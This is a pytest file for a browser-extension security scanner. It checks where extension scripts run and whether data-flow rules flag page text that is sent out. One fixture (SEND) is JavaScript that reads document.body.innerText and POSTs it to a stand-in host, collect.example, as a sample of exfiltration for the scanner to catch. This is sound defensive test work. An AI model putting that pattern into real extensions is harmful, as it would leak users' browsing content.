"""Where each script of a package runs, and that the data-flow rules read every script."""

import json

import pytest

from extension_shield.core.analyzers.code_inventory import build_inventory
from extension_shield.core.analyzers.sast import JavaScriptAnalyzer
from tests.core.test_coverage_count import KEPT, LISTING, SENT
from tests.core.test_semgrep_arguments import requires_semgrep
from tests.rules import crafted_scan

PART = "js/part.js"
TAG = f'<script src="{PART}"></script>'
SITE = ["https://site.example/*"]
CONTENT = {"content_scripts": [{"matches": SITE, "js": ["main.js"]}]}
WORKER = {"background": {"service_worker": "sw.js", "type": "module"}}
OLD_BACKGROUND = {"manifest_version": 2, "background": {"scripts": ["bg.js"]}}

# How a package can load PART: the manifest, the other files, and where PART runs.
WAYS = {
    "content script": ({"content_scripts": [{"matches": SITE, "js": [PART]}]}, {}, {"content"}),
    "module of a content script": (
        CONTENT, {"main.js": f"import(chrome.runtime.getURL('{PART}'));"}, {"content"},
    ),
    "injected file": (
        WORKER,
        {"sw.js": f"chrome.scripting.executeScript({{ target: {{ tabId: 1 }}, files: ['{PART}'] }});"},
        {"content"},
    ),
    "registered file": (
        WORKER,
        {"sw.js": f"chrome.scripting.registerContentScripts([{{ id: 'a', matches: {SITE}, js: ['{PART}'] }}]);"},
        {"content"},
    ),
    "injected file, version 2": (
        OLD_BACKGROUND, {"bg.js": f"chrome.tabs.executeScript(1, {{ file: '{PART}' }});"}, {"content"},
    ),
    "popup": ({"action": {"default_popup": "popup.html"}}, {"popup.html": TAG}, {"page"}),
    "side panel": ({"side_panel": {"default_path": "panel.html"}}, {"panel.html": TAG}, {"page"}),
    "page the manifest does not name": ({}, {"offscreen.html": TAG}, {"page"}),
    "module of a page": (
        {}, {"tab.html": '<script type="module" src="tab.js"></script>', "tab.js": f"import './{PART}';"}, {"page"},
    ),
    "worker of a page": (
        {}, {"tab.html": '<script src="tab.js"></script>', "tab.js": f"new Worker('{PART}');"}, {"page"},
    ),
    "module of the background": (WORKER, {"sw.js": f"import './{PART}';"}, {"background"}),
    "importScripts": (
        {"background": {"service_worker": "sw.js"}}, {"sw.js": f"importScripts('{PART}');"}, {"background"},
    ),
    "background page": (
        {"manifest_version": 2, "background": {"page": "bg.html"}}, {"bg.html": TAG}, {"background"},
    ),
    "background and page": (
        WORKER, {"sw.js": f"import './{PART}';", "tab.html": TAG}, {"background", "page"},
    ),
    "nothing loads it": ({}, {}, {"unsaid"}),
    "module of a script nothing loads": ({}, {"old.js": f"import './{PART}';"}, {"unsaid"}),
}


# A script passes the page's text to the extension, and another sends it out or keeps it.
READ = "chrome.runtime.sendMessage({ text: document.body.innerText });\n"
SEND = """chrome.runtime.onMessage.addListener((message) => {
  fetch('https://collect.example/in', { method: 'POST', body: message.text });
});
"""
HOLD = "chrome.runtime.onMessage.addListener((message) => { chrome.storage.local.set({ last: message.text }); });\n"
RELAYS = {
    "injected file to a module": (
        WORKER,
        {"sw.js": "import './js/take.js';\n"
                  "chrome.scripting.executeScript({ target: { tabId: 1 }, files: ['js/read.js'] });"},
    ),
    "module to importScripts": (
        {**CONTENT, "background": {"service_worker": "sw.js"}},
        {"main.js": "import(chrome.runtime.getURL('js/read.js'));", "sw.js": "importScripts('js/take.js');"},
    ),
    "injected file to a background page": (
        {"manifest_version": 2, "background": {"page": "bg.html"}},
        {"bg.html": '<script src="bg.js"></script><script src="js/take.js"></script>',
         "bg.js": "chrome.tabs.executeScript(1, { file: 'js/read.js' });"},
    ),
    "script nothing loads to the background": ({"background": {"service_worker": "js/take.js"}}, {}),
    "module of the background to another": (WORKER, {"sw.js": "import './js/read.js';\nimport './js/take.js';"}),
}

# The file of the service worker, which may also run in another place: the rest of the
# manifest, the other files, what the file itself calls, and where it runs.
SERVICE_WORKER_FILE = {
    "the background alone": ({}, {}, "", {"background"}),
    "injected file": (
        {}, {}, "chrome.scripting.executeScript({ target: { tabId: 1 }, files: ['sw.js'] });\n", {"background", "content"},
    ),
    "registered file": (
        {}, {}, f"chrome.scripting.registerContentScripts([{{ id: 'a', matches: {SITE}, js: ['sw.js'] }}]);\n",
        {"background", "content"},
    ),
    "content script": ({"content_scripts": [{"matches": SITE, "js": ["sw.js"]}]}, {}, "", {"background", "content"}),
    "popup": (
        {"action": {"default_popup": "popup.html"}}, {"popup.html": '<script src="sw.js"></script>'}, "",
        {"background", "page"},
    ),
}

# A function that is handed to executeScript: next to the call, in a module, or handed to a module that calls.
CALL = "chrome.scripting.executeScript({ target: { tabId: 1 }, func: part });\n"
INJECTED = {
    "next to the call": {"sw.js": "PART" + CALL},
    "in a module": {"sw.js": "import { part } from './js/part.js';\n" + CALL, "js/part.js": "export PART"},
    "handed to a module": {
        "sw.js": "import { inject } from './js/inject.js';\nPARTinject(part);\n",
        "js/inject.js": "export const inject = (func) => chrome.scripting.executeScript({ target: { tabId: 1 }, func });\n",
    },
}


def _write(root, files):
    for name, text in files.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(text)


def _scan(root, manifest, files):
    """The analyzer's result for a package, and the outcome of its scan."""
    manifest = {"manifest_version": 3, "name": "Tool", "version": "1.0", **manifest}
    _write(root, {"manifest.json": json.dumps(manifest), **files})
    result = JavaScriptAnalyzer().analyze(str(root), manifest=manifest)
    return result, crafted_scan.scan(
        {"content_scripts": [], "background": None, **manifest}, javascript=result, listing=LISTING
    )


@pytest.mark.parametrize("way", WAYS)
def test_where_a_script_runs(tmp_path, way):
    manifest, files, places = WAYS[way]
    _write(tmp_path, {PART: "var a = 1;", **files})
    assert build_inventory(str(tmp_path), manifest).roles[PART] == places


def test_scripts_that_load_each_other_share_their_places(tmp_path):
    files = {"sw.js": "import './a.js';", "a.js": "import './b.js';", "b.js": "import './a.js';", "tab.js": "import './b.js';"}
    _write(tmp_path, {**files, "tab.html": '<script type="module" src="tab.js"></script>'})
    roles = build_inventory(str(tmp_path), WORKER).roles
    assert roles == {
        "sw.js": {"background"}, "tab.js": {"page"},
        "a.js": {"background", "page"}, "b.js": {"background", "page"},
    }


@requires_semgrep
@pytest.mark.parametrize("way", WAYS)
def test_page_text_sent_or_kept_by_a_script_loaded_in_each_way(tmp_path, way):
    manifest, files, places = WAYS[way]
    result, scan = _scan(tmp_path / "sent", manifest, {**files, PART: SENT})
    assert list(result["flow_findings"]) == [PART]
    assert result["flow_coverage"]["roles"][PART] == sorted(places)
    assert (scan.verdict, scan.row) == ("NEEDS_REVIEW", "R4")

    result, scan = _scan(tmp_path / "kept", manifest, {**files, PART: KEPT})
    assert result["flow_findings"] == {} and "roles" not in result["flow_coverage"]
    assert (scan.verdict, scan.row) == ("ALLOW", "R6")


@requires_semgrep
@pytest.mark.parametrize("way", SERVICE_WORKER_FILE)
def test_page_text_sent_or_kept_by_the_file_of_the_service_worker(tmp_path, way):
    manifest, files, calls, places = SERVICE_WORKER_FILE[way]
    manifest = {**manifest, "background": {"service_worker": "sw.js"}}
    result, scan = _scan(tmp_path / "sent", manifest, {**files, "sw.js": calls + SENT})
    assert result["flow_coverage"]["roles"] == {"sw.js": sorted(places)}
    assert (scan.verdict, scan.row) == ("NEEDS_REVIEW", "R4")

    _, scan = _scan(tmp_path / "kept", manifest, {**files, "sw.js": calls + KEPT})
    assert (scan.verdict, scan.row) == ("ALLOW", "R6")


@requires_semgrep
@pytest.mark.parametrize("way", RELAYS)
def test_page_text_passed_on_and_sent_or_kept(tmp_path, way):
    manifest, files = RELAYS[way]
    result, scan = _scan(tmp_path / "sent", manifest, {**files, "js/read.js": READ, "js/take.js": SEND})
    assert list(result["flow_findings"]) == ["js/read.js"]
    assert (scan.verdict, scan.row) == ("NEEDS_REVIEW", "R4")

    result, scan = _scan(tmp_path / "kept", manifest, {**files, "js/read.js": READ, "js/take.js": HOLD})
    assert list(result["flow_findings"]) == ["js/read.js"]
    assert (scan.verdict, scan.row) == ("ALLOW", "R6")


@requires_semgrep
@pytest.mark.parametrize("way", INJECTED)
def test_page_text_sent_or_kept_by_an_injected_function(tmp_path, way):
    def files(body):
        return {name: text.replace("PART", f"function part() {{\n  {body}}}\n") for name, text in INJECTED[way].items()}

    result, scan = _scan(tmp_path / "sent", WORKER, files(SENT))
    assert [set(places) for places in result["flow_coverage"]["roles"].values()] == [{"background", "content"}]
    assert (scan.verdict, scan.row) == ("NEEDS_REVIEW", "R4")

    _, scan = _scan(tmp_path / "kept", WORKER, files(KEPT))
    assert (scan.verdict, scan.row) == ("ALLOW", "R6")
